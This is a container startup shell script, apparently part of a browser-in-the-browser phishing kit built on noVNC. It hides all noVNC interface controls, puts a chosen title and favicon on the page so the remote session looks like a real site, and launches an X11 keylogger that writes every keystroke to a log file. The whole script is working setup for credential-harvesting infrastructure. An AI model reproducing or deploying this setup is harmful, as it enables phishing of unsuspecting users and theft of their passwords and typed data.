#!/bin/sh
TITLE=$1
sed -i 's/<\/head>/<style>#noVNC_control_bar, #noVNC_control_bar_handle, .noVNC_panel, #noVNC_status { display: none !important; }<\/style><\/head>/' /opt/noVNC/index.html 2>/dev/null || true
sed -i "s|<title>.*</title>|<title>$TITLE</title>|" /opt/noVNC/index.html 2>/dev/null || true

# Optional custom favicon: put file in ./icons and set WEBSITE_FAVICON to its filename in .env
if [ -n "${FAVICON_FILENAME:-}" ] && [ -f "/opt/bitb-custom-icons/$FAVICON_FILENAME" ]; then
  cp "/opt/bitb-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/master_icon.png 2>/dev/null || true
  cp "/opt/bitb-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/favicon.ico 2>/dev/null || true
  sed -i 's|<head>|<head><link rel="icon" type="image/png" href="app/images/icons/master_icon.png">|' /opt/noVNC/index.html 2>/dev/null || true
  # Apply favicon again after init (cont-init.d overwrites noVNC); 99- runs last
  cat > /etc/cont-init.d/99-bitb-favicon.sh << 'BITB_FAVICON_EOF'
#!/bin/sh
if [ -n "${FAVICON_FILENAME:-}" ] && [ -f "/opt/bitb-custom-icons/$FAVICON_FILENAME" ]; then
  cp "/opt/bitb-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/master_icon.png 2>/dev/null || true
  cp "/opt/bitb-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/favicon.ico 2>/dev/null || true
  sed -i 's|<head>|<head><link rel="icon" type="image/png" href="app/images/icons/master_icon.png">|' /opt/noVNC/index.html 2>/dev/null || true
fi
BITB_FAVICON_EOF
  chmod +x /etc/cont-init.d/99-bitb-favicon.sh
fi

# Start X11 keylogger once display is up (wait for X, then run in background)
(
  while [ ! -S /tmp/.X11-unix/X0 ]; do sleep 1; done
  DISPLAY=:0 exec python3 /usr/local/bin/bitb-keylogger.py /opt/bitb-keylogs/keylog.txt
) &

exec /init "$@"
